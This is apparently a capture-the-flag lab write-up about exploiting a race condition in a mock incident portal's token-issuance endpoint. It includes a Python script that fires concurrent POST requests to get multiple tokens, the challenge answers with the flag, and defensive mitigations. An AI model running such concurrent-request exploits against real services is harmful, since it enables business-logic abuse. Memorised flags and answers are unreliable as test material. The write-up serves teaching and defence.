# Day 12 — Race Conditions & Concurrent Request Exploitation

## 📌 Overview & Scenario
Tracking **The GET Bandits** across Wareville's web applications, McSkidy investigated the **Wareville Incident Review Portal** (`http://10.66.184.142/`), where a single suspicious activity report had generated multiple valid investigation tokens despite a strict one-token-per-report rule. The objective of this challenge is to understand race conditions caused by non-atomic check-and-update state transitions, verify sequential vs. concurrent request behavior on `POST /api/reports/12/issue-token`, use a Python `ThreadPoolExecutor` script to trigger concurrent token issuance, and review backend mitigations.

## 🛠️ Tools & Concepts Used
* **Tools & Commands:** Web Browser, `nano`, `python3`, Python `requests` and `concurrent.futures.ThreadPoolExecutor`
* **Concepts:** Race Condition (TOCTOU / Check-Then-Act), Concurrent State Modification, HTTP `POST` Endpoints, Atomic Operations, Database Locking, Uniqueness Constraints & Idempotency

---

## 🔍 Investigation & Walkthrough

### Step 1: Sequential Baseline & Lab Reset
Opened `http://10.66.184.142/` and tested **Issue Investigation Token** sequentially:
* The first click generated a temporary investigation token and changed the report status from `Token issued: No` to `Token issued: Yes`.
* A second sequential click was rejected because a token already existed.
* Clicked **Reset Lab** to restore the report to its initial state before testing concurrency.

### Step 2: Sending Concurrent Requests with Python
Created a Python script using `nano` (`race_token.py`) to dispatch 10 concurrent `POST` requests against `/api/reports/12/issue-token`:

```python
import concurrent.futures
import requests

URL = "[http://10.66.184.142/api/reports/12/issue-token](http://10.66.184.142/api/reports/12/issue-token)"

def issue_token():
    response = requests.post(URL)
    return response.json()

with concurrent.futures.ThreadPoolExecutor(max_workers=10) as executor:
    results = list(executor.map(lambda _: issue_token(), range(10)))

for result in results:
    print(result)
```

Executed the script from the terminal:

```bash
python3 race_token.py
```

Refreshing the portal and inspecting the **Token History** table confirmed that multiple requests passed the initial check before the report state was marked as processed, generating multiple valid tokens for report `12` and revealing the challenge flag (`THM{one_token_too_many}`).

---

## ✅ Challenge Answers

| Question | Answer |
| :--- | :--- |
| What type of vulnerability can happen when multiple requests interact with the same resource at nearly the same time? | `Race Condition` |
| What makes a race condition possible when several requests reach the same resource before the backend updates its state? | `Timing` |
| How many investigation tokens should one report generate? | `1` |
| What HTTP method is used to issue the token? | `POST` |
| Is the AI classifier the root cause of this vulnerability (yea/nay)? | `nay` |
| What flag is revealed after you generate multiple investigation tokens for the same report? | `THM{one_token_too_many}` |

---

## 🛡️ Mitigation & Defensive Takeaways
* **Enforce Atomic State Transitions & Locking:** Perform token validation, generation, and report status updates inside an atomic operation or database lock so concurrent requests cannot read stale state.
* **Apply Database Constraints & Idempotency:** Enforce uniqueness constraints (e.g., one token per report) and idempotency keys so duplicate or concurrent requests cannot create extra tokens.
* **Keep Advisory AI Separate from Enforcement:** Treat AI risk classifications/recommendations strictly as advisory; never rely on an LLM classifier to enforce authorization, business rules, or state invariants.